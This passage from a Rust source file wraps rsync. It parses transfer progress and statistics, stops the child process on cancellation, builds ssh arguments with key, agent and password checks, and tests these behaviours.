    let mut sent_summary: Option<RsyncStats> = None;
    let mut warnings = Vec::<String>::new();

    loop {
        line.clear();
        match reader.read_line(&mut line).await {
            Ok(0) => break,
            Ok(_) => {}
            Err(_) => break,
        }

        if let Some(evt) = parse_line(&line) {
            match evt {
                RsyncEvent::Progress { bytes, percent, .. } => {
                    if let Some(ref mut sink) = progress {
                        // rsync --info=progress2 gives cumulative bytes transferred
                        // and percent complete; derive an approximate total from them.
                        // When percent == 0 early on the total is unknown (0) and the
                        // sink treats the bar as indeterminate.
                        let total = if percent > 0 {
                            bytes.saturating_mul(100) / percent as u64
                        } else {
                            0
                        };
                        sink(bytes, total);
                    }
                }
                RsyncEvent::Summary {
                    sent,
                    received,
                    bytes_per_sec: _,
                    total_size,
                    speedup,
                } => {
                    // Two summary lines per run: merge partials.
                    if total_size > 0 {
                        stats.total_size = total_size;
                        stats.speedup = speedup;
                    }
                    if sent + received > 0 {
                        stats.bytes_sent = sent;
                        stats.bytes_received = received;
                    }
                    sent_summary = Some(stats.clone());
                }
                RsyncEvent::Warning { message } => {
                    warnings.push(message);
                }
                RsyncEvent::Error { .. } | RsyncEvent::FileStart { .. } => {
                    // Errors surface via exit status + stderr; FileStart currently no-op.
                }
            }
        }
    }

    stats.warnings = warnings;
    sent_summary.unwrap_or(stats)
}

/// A running `rsync`, asked to end when this is dropped before it did: Stop
/// drops the transfer, and the program would go on and replace the file. By
/// SIGTERM, which `rsync` answers by ending the processes it started and
/// removing its temporary; a kill would reach the first process alone.
#[cfg(unix)]
struct RunningRsync(tokio::process::Child);

#[cfg(unix)]
impl Drop for RunningRsync {
    fn drop(&mut self) {
        // `None` once its end was waited for: the number may be another's then.
        if let Some(pid) = self.0.id().and_then(|pid| libc::pid_t::try_from(pid).ok()) {
            // SAFETY: `kill` takes no pointer, and `pid` is a child of this
            // process that nobody has waited for.
            unsafe { libc::kill(pid, libc::SIGTERM) };
        }
    }
}

/// Execute a configured rsync [`Command`], streaming stdout through the parser
/// and collecting stats.
#[cfg(unix)]
async fn run_rsync(
    mut cmd: Command,
    mut progress: Option<DeltaProgressSink>,
) -> Result<RsyncStats, RsyncError> {
    // The rsync output parser (`rsync_output`) uses locale-tolerant number
    // parsing (`number_parsing`) that accepts both en_US ("1,048,576" / "1.00")
    // and it_IT / de_DE / fr_FR ("1.048.576" / "1,00") conventions. No LC_*
    // override is needed: the child process inherits the caller's locale and
    // the parser adapts. Keeping locale inheritance means any future error
    // messages from rsync stay in the user's language.
    cmd.stdout(Stdio::piped()).stderr(Stdio::piped());

    let start = Instant::now();
    let mut child = cmd
        .spawn()
        .map(RunningRsync)
        .map_err(|e| RsyncError::SpawnFailed(e.to_string()))?;

    let stdout = child
        .0
        .stdout
        .take()
        .ok_or_else(|| RsyncError::SpawnFailed("no stdout pipe".into()))?;
    let stderr = child
        .0
        .stderr
        .take()
        .ok_or_else(|| RsyncError::SpawnFailed("no stderr pipe".into()))?;

    let stdout_task = tokio::spawn(async move {
        let reader = BufReader::new(stdout);
        process_rsync_stdout(reader, &mut progress).await
    });

    let stderr_task = tokio::spawn(async move {
        let mut reader = BufReader::new(stderr);
        let mut buf = String::new();
        let _ = reader.read_to_string(&mut buf).await;
        buf
    });

    let exit = child.0.wait().await.map_err(RsyncError::Io)?;
    let mut stats = stdout_task.await.unwrap_or_default();
    let stderr_output = stderr_task.await.unwrap_or_default();

    if !exit.success() {
        return Err(RsyncError::TransferFailed {
            exit: exit.code().unwrap_or(-1),
            stderr: stderr_output,
        });
    }

    stats.duration_ms = start.elapsed().as_millis() as u64;
    Ok(stats)
}

#[cfg(all(test, unix))]
mod tests {
    use super::*;
    use crate::delta_transport::DeltaProgressSink;
    use std::sync::{Arc, Mutex};

    /// Stop drops the transfer. The program it runs must not go on and replace
    /// the file: here a shell stands in for it, and writes one after a while.
    #[tokio::test]
    async fn a_dropped_transfer_ends_the_program_it_runs() {
        let dir = tempfile::tempdir().unwrap();
        let (started, wrote) = (dir.path().join("started"), dir.path().join("wrote"));
        let mut cmd = Command::new("sh");
        cmd.arg("-c")
            .arg(r#": > "$1"; sleep 2; : > "$2""#)
            .arg("sh");
        cmd.arg(&started).arg(&wrote);
        {
            let transfer = run_rsync(cmd, None);
            tokio::pin!(transfer);
            let started = async {
                while !started.exists() {
                    tokio::time::sleep(std::time::Duration::from_millis(10)).await;
                }
            };
            let limit = std::time::Duration::from_secs(20);
            tokio::select! {
                ended = &mut transfer => panic!("it ended by itself: {ended:?}"),
                up = tokio::time::timeout(limit, started) => up.expect("the program never ran"),
            }
        }
        tokio::time::sleep(std::time::Duration::from_secs(4)).await;
        assert!(!wrote.exists(), "the program went on after Stop");
    }

    /// The status is all that the program says of an upload, and a download has
    /// no upload to prove.
    #[tokio::test]
    async fn an_upload_by_the_program_is_proved_by_its_status() {
        let ends_with = |status: &str| {
            let mut cmd = Command::new("sh");
            cmd.arg("-c").arg(format!("exit {status}"));
            cmd
        };
        let upload = run_rsync_upload(ends_with("0"), None).await.unwrap();
        assert_eq!(upload.upload_proof, Some("exit-status"));
        let download = run_rsync(ends_with("0"), None).await.unwrap();
        assert_eq!(download.upload_proof, None);
        let refused = run_rsync_upload(ends_with("23"), None).await;
        assert!(
            matches!(refused, Err(RsyncError::TransferFailed { exit: 23, .. })),
            "{refused:?}"
        );
    }

    #[test]
    fn extract_version_full_banner() {
        let line = "rsync  version 3.2.7  protocol version 31";
        assert_eq!(extract_version(line).as_deref(), Some("3.2.7"));
        assert_eq!(extract_protocol(line), Some(31));
    }

    #[test]
    fn extract_version_minimal() {
        let line = "rsync version 3.0.9 protocol version 30";
        assert_eq!(extract_version(line).as_deref(), Some("3.0.9"));
        assert_eq!(extract_protocol(line), Some(30));
    }

    #[test]
    fn extract_protocol_rejects_garbage() {
        assert_eq!(extract_protocol("no protocol here"), None);
    }

    #[test]
    fn shell_escape_passes_safe_chars() {
        assert_eq!(
            shell_escape("/home/user/.ssh/id_ed25519"),
            "/home/user/.ssh/id_ed25519"
        );
    }

    #[test]
    fn shell_escape_quotes_spaces() {
        assert_eq!(shell_escape("/path with space"), "'/path with space'");
    }

    #[test]
    fn shell_escape_escapes_single_quote() {
        let escaped = shell_escape("it's");
        assert!(escaped.starts_with('\''));
        assert!(escaped.ends_with('\''));
    }

    #[test]
    fn base_rsync_flags_always_include_secluded_args() {
        // CLAUDE-AV-B3-02: `-s` must be present on every rsync invocation so a
        // crafted remote filename can never reach the remote shell.
        assert!(base_rsync_flags(&RsyncConfig::default()).contains(&"-s"));
        let cfg = RsyncConfig {
            compress: true,
            progress: true,
            ..Default::default()
        };
        let flags = base_rsync_flags(&cfg);
        assert!(
            flags.contains(&"-s"),
            "secluded-args must survive with options"
        );
        assert!(flags.contains(&"-z"));
        assert!(flags.contains(&"--info=progress2"));
        assert!(flags.contains(&"--stats"));
    }

    #[test]
    fn ssh_e_arg_requires_key() {
        let cfg = RsyncConfig {
            ssh_key_path: None,
            ..Default::default()
        };
        match build_ssh_e_arg(&cfg) {
            Err(RsyncError::HardRejection(message)) => {
                assert!(message.contains("neither ssh_key_path nor ssh_password"));
            }
            other => panic!("expected hard rejection for empty auth, got {:?}", other),
        }
    }

    #[test]
    fn ssh_e_arg_rejects_missing_key() {
        let cfg = RsyncConfig {
            ssh_key_path: Some(PathBuf::from("/definitely/not/a/key")),
            ..Default::default()
        };
        match build_ssh_e_arg(&cfg) {
            Err(RsyncError::MissingKey(_)) => {}
            other => panic!("expected MissingKey, got {:?}", other),
        }
    }

    /// A session that logged in with a key keeps that key in memory. The
    /// `rsync` binary would hand `ssh -i` a path, and the file there can be a
    /// different key by now, so no `ssh` command is built at all, even when
    /// a readable key path is also present in the config.
    #[test]
    fn ssh_e_arg_refuses_a_session_key_pinned_in_memory() {
        let key = PathBuf::from("/etc/hostname");
        if !key.exists() {
            return; // Skip on non-Linux CI
        }
        let pinned =
            russh::keys::PrivateKey::random(&mut rand_010::rng(), russh::keys::Algorithm::Ed25519)
                .expect("ed25519 key");
        for ssh_key_path in [None, Some(key)] {
            let cfg = RsyncConfig {
                ssh_key_path,
                pinned_private_key: Some(std::sync::Arc::new(pinned.clone())),
                ..Default::default()
            };
            assert!(cfg.validate_auth_material().is_ok());
            match build_ssh_e_arg(&cfg) {
                Err(RsyncError::MissingKey(message)) => {
                    assert!(message.contains("pinned in memory"), "{message}")
                }
                other => panic!("expected MissingKey, got {:?}", other),
            }
        }
    }

    #[test]
    fn ssh_e_arg_shape() {
        // Use /etc/hostname which is guaranteed to exist and readable on Linux CI.
        let key = PathBuf::from("/etc/hostname");
        if !key.exists() {
            return; // Skip on non-Linux CI
        }
        let cfg = RsyncConfig {
            ssh_key_path: Some(key),
            ssh_port: Some(2222),
            strict_host_key_check: "accept-new".into(),
            ..Default::default()
        };
        let arg = build_ssh_e_arg(&cfg).expect("ssh arg");
        assert!(arg.starts_with("ssh"));
        assert!(arg.contains("-p 2222"));
        assert!(arg.contains("-i "));
        assert!(arg.contains("StrictHostKeyChecking=accept-new"));
        assert!(arg.contains("BatchMode=yes"));
    }

    #[test]
    fn auth_validation_accepts_key_method_with_key() {
        let cfg = RsyncConfig {
            auth_method: AuthMethod::SshKey,
            ssh_key_path: Some(PathBuf::from("/tmp/key")),
            ..Default::default()
        };
        assert!(cfg.validate_auth_material().is_ok());
    }

    #[test]
    fn auth_validation_rejects_key_method_without_key() {
        let cfg = RsyncConfig {
            auth_method: AuthMethod::SshKey,
            ssh_password: Some(SecretString::from("pw".to_string())),
            ..Default::default()
        };
        match cfg.validate_auth_material() {
            Err(RsyncError::MissingKey(message)) => {
                assert!(message.contains("auth_method=ssh_key"));
            }
            other => panic!("expected MissingKey, got {:?}", other),
        }
    }

    #[test]
    fn auth_validation_accepts_password_method_with_password() {
        let cfg = RsyncConfig {
            auth_method: AuthMethod::Password,
            ssh_password: Some(SecretString::from("pw".to_string())),
            ..Default::default()
        };
        assert!(cfg.validate_auth_material().is_ok());
    }

    #[test]
    fn auth_validation_rejects_password_method_without_password() {
        let cfg = RsyncConfig {
            auth_method: AuthMethod::Password,
            ssh_key_path: Some(PathBuf::from("/tmp/key")),
            ssh_password: None,
            ..Default::default()
        };
        match cfg.validate_auth_material() {
            Err(RsyncError::MissingPassword) => {}
            other => panic!("expected MissingPassword, got {:?}", other),
        }
    }

    #[test]
    fn auth_validation_hard_rejects_when_all_auth_material_absent() {
        let cfg = RsyncConfig::default();
        match cfg.validate_auth_material() {
            Err(RsyncError::HardRejection(message)) => {
                assert!(message.contains("neither ssh_key_path nor ssh_password"));
            }
            other => panic!("expected HardRejection, got {:?}", other),
        }
    }

    #[test]
    fn auth_validation_accepts_agent_method_without_any_material() {
        // Agent auth carries no static key/password: the running SSH
        // agent holds the keys. validate_auth_material must NOT trip the
        // "neither key nor password" hard guard for this method.
        let cfg = RsyncConfig {
            auth_method: AuthMethod::Agent,
            ssh_key_path: None,
            ssh_password: None,
            ..Default::default()
        };
        assert!(
            cfg.validate_auth_material().is_ok(),
            "Agent auth must be exempt from the static-material hard guard"
        );
    }

    #[cfg(unix)]
    #[test]
    fn ssh_e_arg_agent_method_omits_identity_flag() {
        // Classic Unix fallback for an agent profile: ssh command must
        // be built WITHOUT `-i` (agent-mediated), keep BatchMode=yes,
        // and still honour port + StrictHostKeyChecking.
        let cfg = RsyncConfig {
            auth_method: AuthMethod::Agent,
            ssh_key_path: None,
            ssh_password: None,
            ssh_port: Some(2222),
            strict_host_key_check: "accept-new".into(),
            ..Default::default()
        };
        let arg = build_ssh_e_arg(&cfg).expect("agent ssh arg");
        assert!(arg.starts_with("ssh"));
        assert!(arg.contains("-p 2222"));
        assert!(
            !arg.contains("-i "),
            "agent profile must not pass an identity file: {arg}"
        );
        assert!(arg.contains("StrictHostKeyChecking=accept-new"));
        assert!(arg.contains("BatchMode=yes"));
    }

    #[test]
    fn debug_redacts_password_secret() {
        let cfg = RsyncConfig {
            auth_method: AuthMethod::Password,
            ssh_password: Some(SecretString::from("super-secret-ssh-password".to_string())),
            ..Default::default()
        };
        let debug = format!("{cfg:?}");
        assert!(debug.contains("<redacted>"));
        assert!(!debug.contains("super-secret-ssh-password"));
    }

    #[test]
    fn ssh_e_arg_refuses_password_method_without_leaking_secret() {
        let cfg = RsyncConfig {
            auth_method: AuthMethod::Password,
            ssh_password: Some(SecretString::from("super-secret-ssh-password".to_string())),
            ..Default::default()
        };
        match build_ssh_e_arg(&cfg) {
            Err(RsyncError::PasswordAuthUnsupported) => {}
            other => panic!("expected PasswordAuthUnsupported, got {:?}", other),
        }
    }

    /// A password session's pin cannot ride the `rsync` binary: refused as a
    /// hard rejection, which the delta adapter never turns into a classic
    /// fallback (`transfer_with_delta_maps_hard_rejection_to_hard_error`).
    #[test]
    fn ssh_e_arg_refuses_a_password_pin_as_a_hard_rejection() {
        let cfg = RsyncConfig {
            auth_method: AuthMethod::Password,
            ssh_password: Some(SecretString::from("pinned-session-password".to_string())),
            pinned_password: true,
            ..Default::default()
        };
        match build_ssh_e_arg(&cfg) {
            Err(RsyncError::HardRejection(reason)) => {
                assert!(reason.contains("PinnedPasswordMismatch"), "{reason}");
                assert!(!reason.contains("pinned-session-password"));
            }
            other => panic!("expected HardRejection, got {:?}", other),
        }
        // D1: the same with no password at all (a key path set, so the
        // credential check would answer MissingPassword, not its "neither"
        // rejection), and with a pinned key too (MissingKey otherwise): the
        // pin decides before any credential check.
        for cfg in [
            RsyncConfig {
                auth_method: AuthMethod::Password,
                ssh_password: None,
                ssh_key_path: Some(std::path::PathBuf::from("/nonexistent/id_ed25519")),
                pinned_password: true,
                ..Default::default()
            },
            RsyncConfig {
                auth_method: AuthMethod::SshKey,
                pinned_private_key: Some(std::sync::Arc::new(
                    russh::keys::PrivateKey::random(
                        &mut rand_010::rng(),
                        russh::keys::Algorithm::Ed25519,
                    )
                    .unwrap(),
                )),
                pinned_password: true,
                ..Default::default()
            },
        ] {
            assert!(
                matches!(
                    build_ssh_e_arg(&cfg),
                    Err(RsyncError::HardRejection(reason)) if reason.contains("PinnedPasswordMismatch")
                ),
                "{cfg:?}"
            );
        }
    }

    /// Feed synthetic `--info=progress2` lines through `process_rsync_stdout`
    /// and assert:
    ///   - Each `Progress` line calls `sink(bytes, total)` with the expected values.
    ///   - `Summary` and `Warning` lines do NOT trigger the sink.
    #[tokio::test]
    async fn process_rsync_stdout_dispatches_progress_not_summary_or_warning() {
        // Three progress lines (50 %, 75 %, 100 %), one summary pair, one warning.
        // The progress regex requires leading whitespace.
        let input = concat!(
            "         5,242,880  50%    2.00MB/s    0:00:02 (xfr#1, to-chk=0/1)\n",
            "         7,864,320  75%    3.00MB/s    0:00:01 (xfr#1, to-chk=0/1)\n",
            "        10,485,760 100%    5.00MB/s    0:00:00 (xfr#1, to-chk=0/1)\n",
            "sent 10,486,108 bytes  received 35 bytes  2,996,040.86 bytes/sec\n",
            "total size is 10,485,760  speedup is 1.00\n",
            "WARNING: some files vanished before they could be transferred\n",
        );

        let calls: Arc<Mutex<Vec<(u64, u64)>>> = Arc::new(Mutex::new(Vec::new()));
        let calls_clone = Arc::clone(&calls);
        let sink: DeltaProgressSink = Box::new(move |transferred, total| {
            calls_clone.lock().unwrap().push((transferred, total));
        });

        let mut progress: Option<DeltaProgressSink> = Some(sink);
        let reader = std::io::Cursor::new(input.as_bytes());
        let async_reader = tokio::io::BufReader::new(reader);
        process_rsync_stdout(async_reader, &mut progress).await;

        let seen = calls.lock().unwrap().clone();

        // Exactly three progress calls: no Summary or Warning extras.
        assert_eq!(seen.len(), 3, "expected 3 sink calls, got: {:?}", seen);

        // 50 %: bytes=5_242_880, total = 5_242_880 * 100 / 50 = 10_485_760
        assert_eq!(
            seen[0],
            (5_242_880, 10_485_760),
            "first progress call mismatch"
        );
        // 75 %: bytes=7_864_320, total = 7_864_320 * 100 / 75 = 10_485_760
        assert_eq!(
            seen[1],
            (7_864_320, 10_485_760),
            "second progress call mismatch"
        );
        // 100 %: bytes=10_485_760, total = 10_485_760 * 100 / 100 = 10_485_760
        assert_eq!(
            seen[2],
            (10_485_760, 10_485_760),
            "third progress call mismatch"
        );
    }

    /// Verify that a `None` sink results in zero calls and does not panic.
    #[tokio::test]
    async fn process_rsync_stdout_none_sink_is_noop() {
        let input = "         5,242,880  50%    2.00MB/s    0:00:02 (xfr#1, to-chk=0/1)\n";
        let mut progress: Option<DeltaProgressSink> = None;
        let reader = tokio::io::BufReader::new(std::io::Cursor::new(input.as_bytes()));
        // Should complete without panicking; no sink to verify.
        process_rsync_stdout(reader, &mut progress).await;
    }
}
